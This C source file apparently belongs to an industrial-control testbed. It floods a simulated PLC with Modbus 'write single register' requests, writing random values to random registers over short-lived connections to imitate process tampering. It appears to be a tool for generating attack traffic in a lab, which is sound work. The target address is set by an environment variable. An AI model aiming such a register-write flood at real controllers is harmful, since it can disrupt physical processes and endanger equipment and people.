/* mt_modbus_attack — floods the twin PLC with Modbus "write single register"
 * requests on short-lived connections, the pattern of an attack that
 * tampers with an industrial process. Only the simulated PLC is touched. */
#include "mt_common.h"

int main(void) {
    int duration = mt_env_int("MT_DURATION", 30);
    const char *plc = mt_env_str("MT_PLC", "172.30.0.20");
    int burst = mt_env_int("MT_BURST", 20);
    double end = mt_now() + duration;
    long conns = 0, writes = 0; uint16_t tid = 1;
    srand((unsigned)time(NULL));
    while (mt_now() < end) {
        int fd = mt_connect(plc, 502, 1000);
        if (fd >= 0) {
            for (int k = 0; k < burst; k++)
                if (mt_modbus_write(fd, tid++, (uint16_t)(rand() % 10), (uint16_t)(rand() % 65535)) > 0) writes++;
            close(fd);
        }
        conns++;
        if (conns % 10 == 0) { printf("[attack] %ld connections, %ld register writes\n", conns, writes); fflush(stdout); }
        mt_sleep_ms(100);
    }
    printf("[attack] done: %ld connections, %ld writes\n", conns, writes);
    return 0;
}
